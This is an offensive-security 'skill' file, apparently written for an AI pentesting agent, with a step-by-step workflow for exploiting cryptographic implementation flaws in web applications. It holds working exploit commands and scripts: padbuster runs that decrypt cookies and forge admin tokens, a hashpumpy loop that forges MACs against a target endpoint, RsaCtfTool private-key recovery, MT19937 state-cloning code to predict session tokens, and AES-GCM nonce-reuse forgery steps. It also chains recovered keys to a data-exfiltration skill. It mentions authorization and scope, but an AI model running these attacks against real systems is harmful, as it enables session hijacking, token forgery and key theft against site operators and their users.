---
name: offensive-crypto-attacks
description: 'Identifies and exploits cryptographic implementation weaknesses in real-world
  applications -- not breaks against mathematical primitives, but against the ways developers
  misuse them. Covers padding oracle attacks against CBC-mode PKCS7 (Vaudenay attack via
  padbuster), ECB block manipulation (cut-and-paste, byte-at-a-time decryption), hash length
  extension against Merkle-Damgard MACs (hashpumpy), RSA parameter weaknesses (small exponent,
  common modulus, Bleichenbacher PKCS1v1.5, Coppersmith via RsaCtfTool), weak PRNG exploitation
  (MT19937 state recovery, time-seeded generators), timing side channels against comparison
  operations, AES-GCM nonce reuse (authentication key recovery and forgery), and key derivation
  weaknesses (insufficient PBKDF2 iterations, missing salts). Use when auditing crypto in
  cookies, tokens, APIs, or stored credentials; when a ciphertext, signed URL, or hashed
  value appears exploitable. Activates for padding oracle, padbuster, ECB mode, hash length
  extension, RSA attack, RsaCtfTool, PRNG prediction, nonce reuse, AES-GCM, and KDF weakness.

  '
domain: cybersecurity
subdomain: cryptography
tags:
- cryptography
- padding-oracle
- ECB
- RSA
- hash-length-extension
- PRNG
- AES-GCM
- padbuster
- RsaCtfTool
- ATT&CK-T1557
- ATT&CK-T1040
- ATT&CK-T1110.002
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1040
- T1110.002
- T1588.004
related_skills:
- offensive-tls-attacks
- offensive-waf-bypass
- offensive-data-exfiltration
---
# Offensive: Cryptographic Implementation Attacks

## When to Use

Use this skill when you encounter cryptographic constructs in an application (encrypted cookies,
signed tokens, hashed credentials, encrypted API parameters, RSA-wrapped secrets) and need to
determine whether the *implementation* -- not the underlying math -- is exploitable. Most
real-world crypto breaks come from padding oracles, ECB misuse, broken MAC constructions,
weak PRNGs, and parameter misconfigurations, not from factoring RSA or breaking AES.

High-value targets:
- **Encrypted session cookies/tokens** -- padding oracle or ECB cut-and-paste can forge admin.
- **MAC-protected parameters** using `H(secret || message)` -- hash length extension appends
  `&admin=true` with a valid signature.
- **RSA public keys** with small exponents or shared primes -- RsaCtfTool automates recovery.
- **Session/token generators** seeded from `time()` or using MT19937 -- predict every future
  token from 624 observed outputs.

**Authorization:** cryptographic analysis of intercepted traffic or tokens requires the same
scope as any application-layer testing. Key recovery or token forging should be demonstrated
in a controlled manner within engagement rules.

## Prerequisites

- `padbuster` (automated padding oracle exploitation).
- `RsaCtfTool` (RSA key/ciphertext attacks).
- `hashpumpy` (hash length extension; `pip install hashpumpy`).
- Python 3 with `pycryptodome`, `gmpy2` (custom exploit scripts).
- SageMath (Coppersmith lattice attacks, GF(2^128) for GCM nonce reuse).
- A proxy (Burp/ZAP) for identifying crypto touchpoints and replaying modified ciphertexts.

## The Crypto Gate (read first -- non-negotiable)

**A ciphertext or hash is not a vulnerability.** The grounding discipline for crypto work:
you must demonstrate a practical consequence -- decryption, forgery, or key recovery -- not
just identify the algorithm.

**NOT an attack result:**
- Identifying "AES-CBC" or "MD5" in use -- that names the algorithm, not a break.
- A short RSA key in a scan report -- test it; many reported "weak keys" are not factorable.
- A PRNG output that "looks predictable" without cloned state or a brute-forced seed.
- An encryption oracle that accepts input -- you need the padding oracle *differential response*.

**IS an attack result:**
- Decrypted plaintext from a padding oracle (show the padbuster output or custom script result).
- A forged session token via ECB cut-and-paste that elevates privilege.
- A hash extension that appends `&admin=true` with a valid MAC accepted by the server.
- An RSA private key recovered by RsaCtfTool (show `d`, or decrypt a ciphertext).
- A cloned PRNG that predicts the next session token (demonstrate by generating it before the
  server does).

## Workflow

### Step 1 -- Identify cryptographic touchpoints and fingerprint
Enumerate every encrypted/signed/hashed value the application exposes.
```bash
# Look for Base64 or hex blobs in cookies, URL params, API responses
# Block-aligned lengths (multiples of 8 or 16) suggest block ciphers
python3 -c "
import base64, sys
blob = base64.b64decode(sys.argv[1])
print(f'Length: {len(blob)} bytes')
print(f'Block-aligned: 8={len(blob)%8==0}, 16={len(blob)%16==0}')
print(f'Hex: {blob.hex()[:80]}...')
" 'BASE64_BLOB_HERE'
```

### Step 2 -- Padding oracle (CBC mode)
Submit modified ciphertext and observe differential responses (different HTTP status codes,
error messages, or timing). A single bit of valid/invalid padding is enough to decrypt.
```bash
# padbuster: decrypt an encrypted cookie value
padbuster http://target.com/app?token=ENCRYPTED ENCRYPTED 16 \
  -cookies "session=ENCRYPTED" \
  -encoding 0 \
  -error "invalid"

# Forge a new plaintext value (e.g., admin session)
padbuster http://target.com/app?token=ENCRYPTED ENCRYPTED 16 \
  -cookies "session=ENCRYPTED" \
  -encoding 0 \
  -error "invalid" \
  -plaintext "admin=true;user=attacker"
```
The oracle signal varies: HTTP 500 vs 200, "bad padding" vs "invalid token", or a timing
difference of a few milliseconds. Adapt the `-error` flag to match the differential.

### Step 3 -- ECB block manipulation
ECB encrypts each block independently -- identical plaintext blocks produce identical
ciphertext blocks. Detect it, then exploit.
```bash
# Detect ECB: send 3 blocks of repeated bytes; look for repeated ciphertext blocks
python3 -c "
import requests
probe = 'A' * 48  # 3 x 16-byte blocks
resp = requests.post('http://target.com/encrypt', data={'input': probe})
ct = bytes.fromhex(resp.text)
blocks = [ct[i:i+16] for i in range(0, len(ct), 16)]
if len(blocks) != len(set(blocks)):
    print('ECB CONFIRMED: repeated ciphertext blocks')
"
```
For byte-at-a-time decryption of a secret the oracle appends: control the alignment so each
unknown byte is the last byte of a block, then brute-force 256 candidates per position.

### Step 4 -- Hash length extension
When the MAC is `H(secret || message)` using MD5/SHA1/SHA256 (Merkle-Damgard), extend the
message without knowing the secret.
```bash
pip install hashpumpy
python3 -c "
import hashpumpy, requests
original_mac = 'a1b2c3d4e5f6...'
original_data = 'user=guest&expire=2025'
append = '&admin=true'
for key_len in range(8, 33):
    new_mac, new_data = hashpumpy.hashpump(original_mac, original_data, append, key_len)
    resp = requests.get(f'http://target.com/api?data={new_data.hex()}&mac={new_mac}')
    if resp.status_code == 200 and 'admin' in resp.text:
        print(f'Key length: {key_len}, forged MAC: {new_mac}')
        break
"
```
HMAC (`H(K xor opad || H(K xor ipad || message))`) is not vulnerable. If you confirm HMAC
in use, pivot to other vectors.

### Step 5 -- RSA parameter attacks
```bash
# RsaCtfTool: automated analysis of RSA public keys
RsaCtfTool --publickey pubkey.pem --private
RsaCtfTool --publickey pubkey.pem --uncipherfile ciphertext.bin
# Multiple keys: check for shared primes (common factor)
RsaCtfTool --publickey "key1.pem,key2.pem" --private
# Specific attacks
RsaCtfTool --publickey pubkey.pem --attack wiener    # small d
RsaCtfTool --publickey pubkey.pem --attack fermat    # close p, q
```
Small exponent (e=3) with short plaintext: ciphertext is just m^3 with no modular reduction
-- take the cube root. Hastad broadcast: same message to e recipients with different moduli --
CRT + e-th root recovers plaintext.

### Step 6 -- PRNG state recovery (MT19937)
Collect 624 consecutive 32-bit outputs, untemper each, and reconstruct the state.
```python
def untemper(y):
    y ^= y >> 18
    y ^= (y << 15) & 0xEFC60000
    tmp = y
    for _ in range(7):
        tmp = y ^ ((tmp << 7) & 0x9D2C5680)
    y = tmp
    tmp = y
    for _ in range(3):
        tmp = y ^ (tmp >> 11)
    y = tmp
    return y

import random
def clone_mt(outputs_624):
    state = (3, tuple([untemper(o) for o in outputs_624] + [624]), None)
    cloned = random.Random()
    cloned.setstate(state)
    return cloned
```
Time-seeded PRNGs: narrow the seed window to the request timestamp +/- seconds and brute-force.

### Step 7 -- AES-GCM nonce reuse
Reusing a nonce with the same key allows recovery of the GHASH authentication key H and
enables both plaintext XOR recovery and tag forgery for arbitrary messages.
```python
# Given ct1, ct2 encrypted under the same key and nonce:
xor_plaintexts = bytes(a ^ b for a, b in zip(ct1, ct2))
# tag1 XOR tag2 = GHASH(H, aad1||ct1) XOR GHASH(H, aad2||ct2)
# Solve the resulting polynomial in GF(2^128) to recover H (use SageMath)
```

## Crypto Attack Reference

| Target | Tool / Technique | Indicator |
|--------|-----------------|-----------|
| Encrypted cookie (CBC) | padbuster | Differential response on modified ciphertext |
| Encrypted token (ECB) | Custom Python | Repeated blocks in ciphertext |
| MAC = H(secret + msg) | hashpumpy | Merkle-Damgard hash, message + MAC in URL/cookie |
| RSA public key | RsaCtfTool | Small key, small e, shared modulus, PKCS1v1.5 |
| Session token (PRNG) | MT19937 clone | 624+ sequential outputs from random.randint/token |
| Auth endpoint | Timing script | Response time varies per byte position |
| AES-GCM API | Nonce analysis | Same nonce used across multiple encryptions |
| Password-derived key | hashcat / custom | Single-pass hash, low PBKDF2 iterations |

## Validation Gate (before reporting)

1. **What did you actually recover or forge?** Show the decrypted plaintext (padding oracle),
   the forged token that grants admin (ECB/length-extension), the recovered private key
   (RSA), or the predicted next token (PRNG). A named algorithm is not a finding.
2. **What does the victim lose?** Session hijack (any user), signature bypass (arbitrary
   message forgery), key compromise (all encrypted data readable), or token prediction
   (all future sessions). State the concrete impact.
3. **Reproducible?** The oracle endpoint is live, the key/token format is as documented, and
   a second operator can run the same script/tool and get the same result.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Padding oracle** | An observable difference (error, timing) that reveals whether CBC-decrypted plaintext has valid PKCS7 padding |
| **ECB determinism** | ECB encrypts identical blocks identically -- enables cut-and-paste rearrangement and byte-at-a-time decryption |
| **Hash length extension** | Appending data to `H(secret \|\| message)` and computing a valid MAC without knowing the secret |
| **Bleichenbacher** | RSA PKCS#1 v1.5 padding oracle -- ~2^20 queries to decrypt; targets TLS and APIs |
| **MT19937** | The Mersenne Twister PRNG -- its internal state is fully recoverable from 624 observed 32-bit outputs |
| **Nonce reuse (GCM)** | Reusing a nonce under the same AES-GCM key leaks the GHASH auth key, enabling plaintext XOR and tag forgery |

## Tools & Systems

- **padbuster** -- automated padding oracle exploitation for web applications (CBC PKCS7).
- **RsaCtfTool** -- RSA key analysis and ciphertext decryption (Wiener, Fermat, common factor, Coppersmith).
- **hashpumpy** -- Python bindings for hash length extension (MD5/SHA1/SHA256).
- **PyCryptodome** -- building custom crypto exploit payloads and oracles.
- **SageMath** -- lattice-based Coppersmith attacks, GF(2^128) polynomial solving for GCM nonce reuse.
- **hashcat** -- offline cracking of weak KDFs and password hashes.

## Common Pitfalls

- **Calling "uses AES-CBC" a vulnerability.** CBC is fine with proper padding validation and
  an HMAC. The vulnerability is the *oracle*, not the mode.
- **Assuming HMAC is length-extensible.** HMAC's nested construction prevents extension; only
  bare `H(secret || message)` is vulnerable. Confirm the construction before wasting time.
- **Ignoring encoding layers.** The ciphertext may be Base64 + URL-encoded + hex. Decode fully
  before measuring block alignment or modifying bytes.
- **Reporting a "weak RSA key" from a scan without testing.** Many 1024-bit keys are still
  not factorable in a reasonable time. Run RsaCtfTool and report only if it succeeds.
- **Collecting too few PRNG outputs.** You need exactly 624 *consecutive* 32-bit values for
  MT19937 cloning. Gaps or different output widths require adaptation.

## Related Skills & Chains

- **offensive-tls-attacks** -- TLS-layer crypto weaknesses (downgrade, Heartbleed, 0-RTT)
  complement application-layer crypto attacks found here.
- **offensive-waf-bypass** -- encoding/obfuscation techniques overlap when crypto payloads
  must traverse a WAF.
- **offensive-data-exfiltration** -- once you recover keys or forge tokens, exfiltration
  techniques extract the data those secrets protect.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research (Vaudenay EUROCRYPT 2002, Bleichenbacher CRYPTO 1998, Duong & Rizzo WOOT 2010,
Coppersmith J. Cryptology 1997, OWASP Password Storage Cheat Sheet) and tool documentation
(padbuster, RsaCtfTool, hashpumpy).*
